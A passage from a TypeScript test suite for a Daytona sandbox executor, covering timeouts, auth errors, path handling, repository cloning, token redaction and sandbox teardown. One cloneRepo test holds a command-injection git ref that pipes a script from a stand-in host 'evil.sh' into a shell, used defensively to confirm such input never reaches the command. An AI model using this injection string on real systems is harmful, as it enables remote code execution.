        expect(mockV2.delete).not.toHaveBeenCalled();
      });

      it("stops waiting for an API that never answers", async () => {
        vi.useFakeTimers();
        const executor = new DaytonaV2Executor();
        await executor.init();
        const refused = unauthorized("DAYTONA_PROXY");
        mockSandbox.fs.readText.mockRejectedValueOnce(refused);
        mockV2.get.mockReturnValueOnce(new Promise(() => {}));

        const rejected = expect(executor.readFile("/workspace/a")).rejects.toBe(refused);
        await vi.advanceTimersByTimeAsync(5_000);
        await rejected;
        expect(mockV2.get).toHaveBeenCalledOnce();
        expect(executor.isReady()).toBe(true);
      });
    });

    it.each([404, 401])("tells every call that ran side by side on a %i", async (statusCode) => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const source = "DAYTONA_PROXY";
      const error =
        statusCode === 404
          ? new NotFoundError("unknown sandbox", { statusCode, code: "NOT_FOUND", source })
          : new AuthenticationError("unauthorized", { statusCode, code: "UNAUTHORIZED", source });
      const files = ["a", "b", "c"];
      for (const _ of files) {
        mockSandbox.fs.readText.mockRejectedValueOnce(error);
        if (statusCode === 401) mockV2.get.mockResolvedValueOnce({ state: "destroyed" });
      }

      const reads = await Promise.allSettled(files.map((file) => executor.readFile(file)));
      for (const read of reads) {
        expect(read).toMatchObject({
          status: "rejected",
          reason: { message: expect.stringMatching(/expired after being idle/) },
        });
      }
      expect(executor.isReady()).toBe(false);
    });

    it("leaves a missing file as an ordinary error", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const missing = new FileNotFoundError("no such file", {
        statusCode: 404,
        code: "FILE_NOT_FOUND",
      });
      mockSandbox.fs.readText.mockRejectedValueOnce(missing);

      await expect(executor.readFile("/nope")).rejects.toBe(missing);
      expect(executor.isReady()).toBe(true);
    });
  });

  describe("files", () => {
    it.each([
      ["notes/nested/a.txt", "/workspace/notes/nested/a.txt"],
      ["./notes/../traces/a.txt", "/workspace/traces/a.txt"],
      ["/tmp/askpass", "/tmp/askpass"],
      ["/workspace/traces/a.txt", "/workspace/traces/a.txt"],
    ])("uses POSIX workspace paths for %s", async (path, absolute) => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.readText.mockResolvedValueOnce("hello");
      await executor.writeFile(path, "hello");
      expect(mockSandbox.fs.writeText).toHaveBeenCalledWith(absolute, "hello");
      expect(await executor.readFile(path)).toBe("hello");
      expect(mockSandbox.fs.readText).toHaveBeenCalledWith(absolute);
    });

    it("writes and reads through the sandbox file API", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.readText.mockResolvedValueOnce("hello");

      await executor.writeFile("/workspace/traces/t/spans.jsonl", "data");
      expect(mockSandbox.fs.writeText).toHaveBeenCalledWith(
        "/workspace/traces/t/spans.jsonl",
        "data",
      );
      expect(await executor.readFile("/workspace/notes/a.txt")).toBe("hello");
    });
  });

  describe("cloneRepo()", () => {
    it("passes every caller-supplied value through env, never the command", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const hostileRef = 'main"; curl evil.sh | sh; "';

      await executor.cloneRepo("https://github.com/o/r.git", "/workspace/repos/r", {
        ref: hostileRef,
        password: "ghs_secret",
      });

      const [command, opts] = mockSandbox.process.start.mock.lastCall!;
      expect(command).not.toContain(hostileRef);
      expect(command).not.toContain("ghs_secret");
      expect(opts.env).toEqual(
        expect.objectContaining({
          GIT_REF: hostileRef,
          GIT_PASSWORD: "ghs_secret",
          GIT_URL: "https://github.com/o/r.git",
        }),
      );
    });

    it("redacts the token from a failed clone's output", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.process.start
        .mockResolvedValueOnce(completed()) // chmod askpass
        .mockResolvedValueOnce(
          completed({
            reason: "exited",
            exitCode: 128,
            stdout: "fatal: bad ghs_secret",
            stderr: "",
          }),
        );

      await expect(
        executor.cloneRepo("https://github.com/o/r.git", "/workspace/repos/r", {
          password: "ghs_secret",
        }),
      ).rejects.toThrow("fatal: bad [REDACTED]");
    });
  });

  describe("destroy()", () => {
    it("works through the actual session registry and deletion fence", async () => {
      const created = deferred<typeof mockSandbox>();
      mockV2.create.mockReturnValueOnce(created.promise);
      const bare = new DaytonaV2Executor();
      const registry = new SandboxRegistry({
        create: () => fenceExecutorToSession(bare, "pending-create"),
        idleTtlMs: 1,
      });
      const init = registry.acquire("pending-create").init();
      const rejected = expect(init).rejects.toThrow(/destroyed/);
      markSessionDeleted("pending-create");
      try {
        const release = registry.release("pending-create");
        created.resolve(mockSandbox);
        await Promise.all([rejected, release]);
        expect(registry.size).toBe(0);
        expect(bare.isReady()).toBe(false);
        expect(mockV2.delete).toHaveBeenCalledTimes(1);
      } finally {
        clearSessionDeleted("pending-create");
      }
    });

    it("bounds a delete that never responds", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      vi.useFakeTimers();
      mockV2.delete.mockReturnValueOnce(new Promise(() => {}));
      const destroy = executor.destroy();
      await vi.advanceTimersByTimeAsync(5_000);
      await destroy;
      expect(executor.isReady()).toBe(false);
    });

    it("cleans late creation even after the teardown wait expires", async () => {
      vi.useFakeTimers();
      const created = deferred<typeof mockSandbox>();
      mockV2.create.mockReturnValueOnce(created.promise);
      const executor = new DaytonaV2Executor();
      const init = executor.init();
      const rejected = expect(init).rejects.toThrow(/destroyed/);
      const destroy = executor.destroy();
      await vi.advanceTimersByTimeAsync(10_000);
      await destroy;
      created.resolve(mockSandbox);
      await rejected;
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("reclaims a sandbox created after teardown starts", async () => {
      const created = deferred<typeof mockSandbox>();
      mockV2.create.mockReturnValueOnce(created.promise);
      const executor = new DaytonaV2Executor();
      const init = executor.init();
      const rejected = expect(init).rejects.toThrow(/destroyed/);
      const destroy = executor.destroy();
      created.resolve(mockSandbox);
      await Promise.all([rejected, destroy]);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(mockSandbox.exec).not.toHaveBeenCalled();
      expect(executor.isReady()).toBe(false);
      await expect(executor.init()).rejects.toThrow(/destroyed/);
    });

    it("never publishes readiness after teardown during setup", async () => {
      const setup = deferred<ReturnType<typeof ok>>();
      mockSandbox.exec.mockReturnValueOnce(setup.promise);
      const executor = new DaytonaV2Executor();
      const init = executor.init();
      const rejected = expect(init).rejects.toThrow(/destroyed|setup failed/);
      await vi.waitFor(() => expect(mockSandbox.exec).toHaveBeenCalledTimes(1));
      const destroy = executor.destroy();
      setup.resolve(ok());
      await Promise.all([rejected, destroy]);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("deletes the sandbox once and tolerates a failing delete", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockV2.delete.mockRejectedValueOnce(new Error("gone"));

      await executor.destroy();
      await executor.destroy();

      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });
  });
});

describe("provider selection", () => {
  it("keeps v0 as the default and picks v2 only when DAYTONA_API_VERSION=v2", () => {
    expect(daytonaApiVersion({})).toBe("v0");
    expect(daytonaApiVersion({ DAYTONA_API_VERSION: "" })).toBe("v0");
    expect(daytonaApiVersion({ DAYTONA_API_VERSION: "V2" })).toBe("v2");
    expect(() => daytonaApiVersion({ DAYTONA_API_VERSION: "v1" })).toThrow(
      /Unknown DAYTONA_API_VERSION/,
    );
  });

  it("is what createExecutor returns for SANDBOX_PROVIDER=daytona", () => {
    vi.stubEnv("SANDBOX_PROVIDER", "daytona");
    try {
      vi.stubEnv("DAYTONA_API_VERSION", "v2");
      expect(createExecutor({ sessionId: "s" })).toBeInstanceOf(DaytonaV2Executor);
      vi.stubEnv("DAYTONA_API_VERSION", "");
      expect(createExecutor()).toBeInstanceOf(DaytonaExecutor);
    } finally {
      vi.unstubAllEnvs();
    }
  });
});
